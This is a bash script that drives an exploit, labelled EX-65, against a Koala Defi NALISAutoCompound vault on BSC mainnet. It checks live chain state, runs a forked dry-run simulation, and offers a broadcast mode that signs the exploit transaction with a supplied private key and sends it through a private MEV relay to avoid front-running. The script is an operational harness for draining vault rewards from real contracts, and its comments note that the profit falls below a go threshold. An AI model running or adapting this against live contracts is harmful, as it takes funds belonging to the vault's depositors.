#!/usr/bin/env bash
# EX-65 Koala Defi NALISAutoCompound stale-share-price reward snipe (BSC, chain id 56).
# DEFAULTS TO DRY-RUN. Broadcasting additionally requires --broadcast, CONFIRM_BROADCAST=YES and PRIVATE_KEY.
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
RPC_URL="${RPC_URL:?export RPC_URL=<BSC mainnet JSON-RPC>}"
FORK_RPC_URL="${FORK_RPC_URL:-$RPC_URL}"
PIN_BLOCK="${PIN_BLOCK:-140741893}"
SENDER_ADDRESS="${SENDER_ADDRESS:-0x000000000000000000000000000000000000BEEF}"
CAPITAL_BUSD_WEI="${CAPITAL_BUSD_WEI:-6200000000000000000}"
MIN_BUSD_OUT_WEI="${MIN_BUSD_OUT_WEI:-6360000000000000000}"

AUTO=0xF7FAd1cd5744e0a4c041761A9fa81b1C6F81F6Cd
MC=0x7b3cA828e189739660310B47fC89B3a3e8A0E564
NALIS=0xB2EbAa0aD65e9c888008bF10646016f7FcDd73C3
BUSD=0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56
PAIR=0x138ACb44F9f2e4E7F3bbcB7BBb1a268068dC202C
ROUTER=0xcF0feBd3f17CEf5b47b0cD257aCf6025c5BFf3b7
EXPECTED_AUTO_CODEHASH=0x83cb61666d26f942fb8bd2f50d41be452ac552d12d11def06afd4252f0a9e407

abort() { echo "ABORT: $*" >&2; exit 1; }
is_pos() { python3 -c 'import sys; sys.exit(0 if int(sys.argv[1])>0 else 1)' "$1"; }
is_ge() { python3 -c 'import sys; sys.exit(0 if int(sys.argv[1])>=int(sys.argv[2]) else 1)' "$1" "$2"; }

echo "== EX-65 preflight =="
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[ "$CHAIN_ID" = "56" ] || abort "chain-id=$CHAIN_ID expected 56"
CODEHASH="$(cast code "$AUTO" --rpc-url "$RPC_URL" | cast keccak)"
[ "${CODEHASH,,}" = "${EXPECTED_AUTO_CODEHASH,,}" ] || abort "vault code hash mismatch: $CODEHASH"
PENDING="$(cast call "$MC" "pendingNalis(uint256,address)(uint256)" 0 "$AUTO" --rpc-url "$RPC_URL" | awk '{print $1}')"
VAULT_BAL="$(cast call "$AUTO" "balanceOf()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')"
SHARES="$(cast call "$AUTO" "totalShares()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')"
RESERVES="$(cast call "$PAIR" "getReserves()(uint112,uint112,uint32)" --rpc-url "$RPC_URL" | tr '\n' ' ')"
echo "chain_id=$CHAIN_ID router=$ROUTER vault=$AUTO code_hash=$CODEHASH"
echo "pending_nalis_wei=$PENDING vault_balance_wei=$VAULT_BAL totalShares_wei=$SHARES"
echo "pair_reserves=[$RESERVES]"
echo "capital_busd_wei=$CAPITAL_BUSD_WEI min_busd_out_wei=$MIN_BUSD_OUT_WEI"
is_pos "$PENDING" || abort "pendingNalis(0,vault)=0: reward already harvested / opportunity consumed"
is_pos "$SHARES" || abort "totalShares=0: vault state changed"
is_ge "$VAULT_BAL" 4900000000000000000000 || abort "vault balance below expected 4,900 NALIS"
echo "expected: gross BUSD profit ~0.18182 at 6.2 BUSD; net after gas ~\$0.15 (below \$5 threshold; see REPORT.md NO-GO)"

case "$MODE" in
  --dry-run)
    echo "== DRY-RUN (no signing, no broadcast) =="
    SIMULATE_ONLY=1 SENDER_ADDRESS="$SENDER_ADDRESS" \
      CAPITAL_BUSD_WEI="$CAPITAL_BUSD_WEI" MIN_BUSD_OUT_WEI="$MIN_BUSD_OUT_WEI" \
      forge script script/Exploit.s.sol:ExploitScript \
      --fork-url "$FORK_RPC_URL" --fork-block-number "$PIN_BLOCK" -vv
    echo "DRY-RUN complete: no transaction signed or broadcast."
    ;;
  --broadcast)
    [ "${CONFIRM_BROADCAST:-}" = "YES" ] || abort "set CONFIRM_BROADCAST=YES to broadcast"
    : "${PRIVATE_KEY:?export PRIVATE_KEY=<your funded BSC EOA private key>}"
    BCAST_RPC="${PRIVATE_RPC_URL:-https://bsc.rpc.blxrbdn.com}"
    BCAST_CHAIN="$(cast chain-id --rpc-url "$BCAST_RPC")"
    [ "$BCAST_CHAIN" = "56" ] || abort "broadcast chain-id=$BCAST_CHAIN expected 56"
    SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
    SENDER_BUSD="$(cast call "$BUSD" "balanceOf(address)(uint256)" "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')"
    is_ge "$SENDER_BUSD" "$CAPITAL_BUSD_WEI" || abort "sender $SENDER has $SENDER_BUSD wei BUSD, needs $CAPITAL_BUSD_WEI"
    SENDER_BNB="$(cast balance "$SENDER" --rpc-url "$RPC_URL")"
    is_pos "$SENDER_BNB" || abort "sender $SENDER has zero BNB for gas"
    LIVE_PENDING="$(cast call "$MC" "pendingNalis(uint256,address)(uint256)" 0 "$AUTO" --rpc-url "$BCAST_RPC" | awk '{print $1}')"
    is_pos "$LIVE_PENDING" || abort "pendingNalis=0 on broadcast RPC: state already consumed"
    LIVE_CODEHASH="$(cast code "$AUTO" --rpc-url "$BCAST_RPC" | cast keccak)"
    [ "${LIVE_CODEHASH,,}" = "${EXPECTED_AUTO_CODEHASH,,}" ] || abort "broadcast vault code hash mismatch: $LIVE_CODEHASH"
    echo "broadcast preflight OK: sender=$SENDER busd_wei=$SENDER_BUSD bnb_wei=$SENDER_BNB pending_wei=$LIVE_PENDING bcast=$BCAST_RPC"
    echo "WARNING: private relay via ${BCAST_RPC} (bloXroute Protect / 48Club / PancakeSwap MEV Guard supported via PRIVATE_RPC_URL)"
    SIMULATE_ONLY=0 PRIVATE_KEY="$PRIVATE_KEY" \
      CAPITAL_BUSD_WEI="$CAPITAL_BUSD_WEI" MIN_BUSD_OUT_WEI="$MIN_BUSD_OUT_WEI" \
      forge script script/Exploit.s.sol:ExploitScript \
      --rpc-url "$BCAST_RPC" --broadcast --private-key "$PRIVATE_KEY" -vv
    ;;
  *)
    abort "usage: ./run.sh [--dry-run|--broadcast]"
    ;;
esac
